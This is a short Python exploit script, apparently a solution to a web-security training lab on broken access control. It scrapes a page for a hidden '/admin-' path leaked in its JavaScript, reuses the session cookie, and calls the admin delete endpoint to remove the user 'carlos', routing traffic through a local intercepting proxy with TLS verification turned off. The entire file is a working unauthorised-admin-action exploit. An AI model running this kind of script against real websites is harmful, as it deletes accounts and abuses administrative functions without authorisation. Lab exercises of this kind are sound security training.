import requests
import sys
import urllib3
from bs4 import BeautifulSoup
import re
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}
def access_control(url):
	r=requests.get(url,verify=False,proxies=proxies)
	session_cookies=r.cookies.get_dict().get('session')
	soup=BeautifulSoup(r.text,'lxml')
	admin_path_line=soup.find(string=re.compile(r"/admin-"))
	admin_path=re.search("href', '(.*)'",admin_path_line).group(1)
	print(admin_path)
	cookies={'session':session_cookies}
	print(cookies)
	response=requests.get(url+admin_path+'/delete?username=carlos',cookies=cookies,verify=False,proxies=proxies)
	if "200"  in str(response.status_code):
		print("[+] Successfully deleted user Carlos")
	else:
		print("[-] Not successful exploit")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	access_control(url)

